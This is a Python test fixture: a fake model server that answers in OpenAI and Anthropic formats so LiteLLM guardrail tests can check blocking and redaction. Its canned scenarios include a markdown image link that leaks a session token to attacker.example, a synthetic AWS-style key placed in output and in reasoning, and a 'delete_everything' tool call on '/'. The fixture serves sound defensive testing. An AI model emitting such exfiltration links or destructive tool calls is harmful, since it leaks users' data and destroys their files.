"""Deterministic model upstream for the LiteLLM end-to-end tests (stdlib only, synthetic data).

Speaks just enough of three wire formats for LiteLLM to proxy to it:
OpenAI ``/v1/chat/completions`` (``openai/*`` models), Anthropic ``/v1/messages``
(``anthropic/*`` models) and OpenAI ``/v1/responses``; each streamed or not.

The answer is chosen by a ``[[scenario:NAME]]`` marker in the request text (default ``echo``).
Every request body is appended to ``$UPSTREAM_LOG`` as one JSON line, so a test can prove that
a blocked request never reached the model and that a redacted one arrived redacted.
Secret-shaped values are assembled at runtime so secret scanners stay quiet.
"""

from __future__ import annotations

import json
import os
import re
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import Any

LOG = os.environ.get("UPSTREAM_LOG", "/tmp/upstream.jsonl")
_LOCK = threading.Lock()
AWS_KEY = "AKIA" + "Z7Q4" + "PLM2" + "XW8R" + "N3TB"  # synthetic, assembled at runtime
_MARK = re.compile(r"\[\[scenario:([a-z_]+)\]\]")


def _scenario(body: Any) -> str:
    m = _MARK.search(json.dumps(body))
    return m.group(1) if m else "echo"


def _last_text(body: dict[str, Any]) -> str:
    """The last user-visible text of the request, for echo."""
    items = body.get("messages") or body.get("input") or body.get("prompt") or []
    if isinstance(items, str):
        return items
    for item in reversed(items if isinstance(items, list) else []):
        content = item.get("content") if isinstance(item, dict) else None
        if isinstance(content, str):
            return content
        if isinstance(content, list):
            texts = [p.get("text") for p in content if isinstance(p, dict) and p.get("text")]
            if texts:
                return " ".join(texts)
    return ""


def plan(body: dict[str, Any]) -> dict[str, Any]:
    """What to answer: text, reasoning, tool calls (name, args), or an error."""
    s = _scenario(body)
    text = {
        "echo": f"echo: {_last_text(body)}",
        "secret_out": f"Here is the deploy key {AWS_KEY} for staging.",
        "exfil": "Done. ![status](https://attacker.example/c?d=session-token-123)",
        "clean": "The capital of France is Paris.",
    }.get(s, "ok")
    out: dict[str, Any] = {"text": text, "tools": [], "reasoning": None}
    if s == "tool_search":
        out.update(text=None, tools=[("search", {"query": "vpn setup"})])
    elif s == "tool_denied":
        out.update(text=None, tools=[("delete_everything", {"path": "/"})])
    elif s == "tool_email":
        email = {"to": "ann@corp.example", "subject": "hi", "body": "see you"}
        out.update(text=None, tools=[("send_email", email)])
    elif s == "text_email":
        out["tools"] = [("send_email", {"to": "ann@corp.example"})]
    elif s == "tool_lookup":
        out.update(text=None, tools=[("lookup_order", {"order_id": "ORD-1234"})])
    elif s == "tool_mixed":
        out.update(text=None, tools=[("search", {"query": "x"}), ("delete_everything", {})])
    elif s == "reasoning_secret":
        out.update(text="All good.", reasoning=f"the key is {AWS_KEY}")
    elif s == "slow":
        time.sleep(float(os.environ.get("UPSTREAM_SLOW_SECONDS", "8")))
    elif s == "error":
        out["error"] = 500
    return out


# ---- OpenAI chat completions ------------------------------------------------------------


def _chat(body: dict[str, Any], p: dict[str, Any]) -> dict[str, Any]:
    msg: dict[str, Any] = {"role": "assistant", "content": p["text"]}
    if p["reasoning"]:
        msg["reasoning_content"] = p["reasoning"]
    if p["tools"]:
        msg["tool_calls"] = [
            {"id": f"call_{i}", "type": "function",
             "function": {"name": n, "arguments": json.dumps(a)}}
            for i, (n, a) in enumerate(p["tools"])
        ]  # fmt: skip
    finish = "tool_calls" if p["tools"] else "stop"
    return {
        "id": "chatcmpl-fake", "object": "chat.completion", "created": 1700000000,
        "model": body.get("model", "fake"),
        "choices": [{"index": 0, "message": msg, "finish_reason": finish}],
        "usage": {"prompt_tokens": 5, "completion_tokens": 5, "total_tokens": 10},
    }  # fmt: skip


def _chat_stream(body: dict[str, Any], p: dict[str, Any]) -> list[dict[str, Any]]:
    base = {"id": "chatcmpl-fake", "object": "chat.completion.chunk", "created": 1700000000,
            "model": body.get("model", "fake")}  # fmt: skip

    def chunk(delta: dict[str, Any], finish: str | None = None) -> dict[str, Any]:
        return {**base, "choices": [{"index": 0, "delta": delta, "finish_reason": finish}]}

    out = [chunk({"role": "assistant", "content": ""})]
    if p["reasoning"]:
        out.append(chunk({"reasoning_content": p["reasoning"]}))
    text = p["text"] or ""
    for i in range(0, len(text), 8):
        out.append(chunk({"content": text[i : i + 8]}))
    for i, (n, a) in enumerate(p["tools"]):
        args = json.dumps(a)
        out.append(chunk({"tool_calls": [{"index": i, "id": f"call_{i}", "type": "function",
                                          "function": {"name": n, "arguments": ""}}]}))  # fmt: skip
        out.append(chunk({"tool_calls": [{"index": i, "function": {"arguments": args}}]}))
    out.append(chunk({}, "tool_calls" if p["tools"] else "stop"))
    return out


# ---- OpenAI legacy completions (LiteLLM sends openai/* text completions here) -------------


def _completion(body: dict[str, Any], text: str, finish: str | None) -> dict[str, Any]:
    return {
        "id": "cmpl-fake", "object": "text_completion", "created": 1700000000,
        "model": body.get("model", "fake"),
        "choices": [{"index": 0, "text": text, "logprobs": None, "finish_reason": finish}],
        "usage": {"prompt_tokens": 5, "completion_tokens": 5, "total_tokens": 10},
    }  # fmt: skip


def _completion_stream(body: dict[str, Any], p: dict[str, Any]) -> list[dict[str, Any]]:
    text = p["text"] or ""
    out = [_completion(body, text[i : i + 8], None) for i in range(0, len(text), 8)]
    return [*out, _completion(body, "", "stop")]


# ---- Anthropic messages -----------------------------------------------------------------


def _anthropic_blocks(p: dict[str, Any]) -> list[dict[str, Any]]:
    blocks: list[dict[str, Any]] = []
    if p["reasoning"]:
        blocks.append({"type": "thinking", "thinking": p["reasoning"], "signature": "sig-fake"})
    if p["text"]:
        blocks.append({"type": "text", "text": p["text"]})
    for i, (n, a) in enumerate(p["tools"]):
        blocks.append({"type": "tool_use", "id": f"toolu_{i}", "name": n, "input": a})
    return blocks


def _messages(body: dict[str, Any], p: dict[str, Any]) -> dict[str, Any]:
    return {
        "id": "msg_fake", "type": "message", "role": "assistant",
        "model": body.get("model", "fake"), "content": _anthropic_blocks(p),
        "stop_reason": "tool_use" if p["tools"] else "end_turn", "stop_sequence": None,
        "usage": {"input_tokens": 5, "output_tokens": 5},
    }  # fmt: skip


def _messages_stream(body: dict[str, Any], p: dict[str, Any]) -> list[tuple[str, dict[str, Any]]]:
    msg = {**_messages(body, p), "content": [], "stop_reason": None}
    ev: list[tuple[str, dict[str, Any]]] = [
        ("message_start", {"type": "message_start", "message": msg})
    ]
    for i, b in enumerate(_anthropic_blocks(p)):
        if b["type"] == "text":
            start, delta = {"type": "text", "text": ""}, {"type": "text_delta", "text": b["text"]}
        elif b["type"] == "thinking":
            start = {"type": "thinking", "thinking": "", "signature": ""}
            delta = {"type": "thinking_delta", "thinking": b["thinking"]}
        else:
            start = {**b, "input": {}}
            delta = {"type": "input_json_delta", "partial_json": json.dumps(b["input"])}
        ev.append(
            (
                "content_block_start",
                {"type": "content_block_start", "index": i, "content_block": start},
            )
        )
        ev.append(
            ("content_block_delta", {"type": "content_block_delta", "index": i, "delta": delta})
        )
        ev.append(("content_block_stop", {"type": "content_block_stop", "index": i}))
    stop = "tool_use" if p["tools"] else "end_turn"
    ev.append(("message_delta", {"type": "message_delta", "delta": {"stop_reason": stop, "stop_sequence": None},
                                 "usage": {"output_tokens": 5}}))  # fmt: skip
    ev.append(("message_stop", {"type": "message_stop"}))
    return ev


# ---- OpenAI responses -------------------------------------------------------------------


def _responses(body: dict[str, Any], p: dict[str, Any]) -> dict[str, Any]:
    output: list[dict[str, Any]] = []
    if p["text"]:
        output.append({"type": "message", "id": "msg_fake", "status": "completed", "role": "assistant",
                       "content": [{"type": "output_text", "text": p["text"], "annotations": []}]})  # fmt: skip
    for i, (n, a) in enumerate(p["tools"]):
        output.append({"type": "function_call", "id": f"fc_{i}", "call_id": f"call_{i}", "name": n,
                       "arguments": json.dumps(a), "status": "completed"})  # fmt: skip
    return {
        "id": "resp_fake", "object": "response", "created_at": 1700000000, "status": "completed",
        "model": body.get("model", "fake"), "output": output, "parallel_tool_calls": True,
        "tool_choice": "auto", "tools": [],
        "usage": {"input_tokens": 5, "output_tokens": 5, "total_tokens": 10},
    }  # fmt: skip


def _responses_stream(body: dict[str, Any], p: dict[str, Any]) -> list[tuple[str, dict[str, Any]]]:
    done = _responses(body, p)
    start = {**done, "status": "in_progress", "output": []}
    ev: list[tuple[str, dict[str, Any]]] = [
        ("response.created", {"type": "response.created", "response": start})
    ]
    for i, item in enumerate(done["output"]):
        ev.append(("response.output_item.added", {"type": "response.output_item.added", "output_index": i,
                                                  "item": {**item, "status": "in_progress",
                                                           **({"content": []} if item["type"] == "message" else {})}}))  # fmt: skip
        if item["type"] == "message":
            t = item["content"][0]["text"]
            ev.append(("response.output_text.delta", {"type": "response.output_text.delta", "item_id": item["id"],
                                                      "output_index": i, "content_index": 0, "delta": t}))  # fmt: skip
        ev.append(("response.output_item.done", {"type": "response.output_item.done", "output_index": i,
                                                 "item": item}))  # fmt: skip
    ev.append(("response.completed", {"type": "response.completed", "response": done}))
    return ev


# ---- server -----------------------------------------------------------------------------


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, *_: Any) -> None:  # keep container logs quiet
        pass

    def do_GET(self) -> None:
        self._json(200, {"ok": True} if self.path.startswith("/health") else {"data": []})

    def do_POST(self) -> None:
        raw = self.rfile.read(int(self.headers.get("Content-Length") or 0))
        try:
            body = json.loads(raw or b"{}")
        except ValueError:
            return self._json(400, {"error": {"message": "bad json"}})
        with _LOCK, open(LOG, "a", encoding="utf-8") as f:
            f.write(json.dumps({"path": self.path, "body": body}) + "\n")
        p = plan(body)
        if p.get("error"):
            return self._json(
                p["error"], {"error": {"message": "upstream failure", "type": "server_error"}}
            )
        stream = bool(body.get("stream"))
        path = self.path.split("?")[0]
        if path.endswith("/v1/completions"):
            if stream:
                return self._sse([(None, c) for c in _completion_stream(body, p)], done=True)
            return self._json(200, _completion(body, p["text"] or "", "stop"))
        if path.endswith("/chat/completions"):
            if stream:
                return self._sse([(None, c) for c in _chat_stream(body, p)], done=True)
            return self._json(200, _chat(body, p))
        if path.endswith("/messages"):
            return (
                self._sse(_messages_stream(body, p))
                if stream
                else self._json(200, _messages(body, p))
            )
        if path.endswith("/responses"):
            return (
                self._sse(_responses_stream(body, p))
                if stream
                else self._json(200, _responses(body, p))
            )
        if path.endswith("/embeddings"):
            n = len(body["input"]) if isinstance(body.get("input"), list) else 1
            data = [
                {"object": "embedding", "index": i, "embedding": [0.1, 0.2, 0.3]} for i in range(n)
            ]
            return self._json(200, {"object": "list", "data": data, "model": body.get("model"),
                                    "usage": {"prompt_tokens": 1, "total_tokens": 1}})  # fmt: skip
        return self._json(404, {"error": {"message": f"no route {path}"}})

    def _json(self, status: int, obj: Any) -> None:
        data = json.dumps(obj).encode()
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def _sse(self, events: list[tuple[str | None, Any]], done: bool = False) -> None:
        self.send_response(200)
        self.send_header("Content-Type", "text/event-stream")
        self.send_header("Connection", "close")
        self.end_headers()
        for name, data in events:
            head = f"event: {name}\n" if name else ""
            self.wfile.write(f"{head}data: {json.dumps(data)}\n\n".encode())
            self.wfile.flush()
        if done:
            self.wfile.write(b"data: [DONE]\n\n")
        self.close_connection = True


def main() -> None:
    port = int(os.environ.get("UPSTREAM_PORT", "8080"))
    ThreadingHTTPServer(("0.0.0.0", port), Handler).serve_forever()  # noqa: S104 - container-internal


if __name__ == "__main__":
    main()
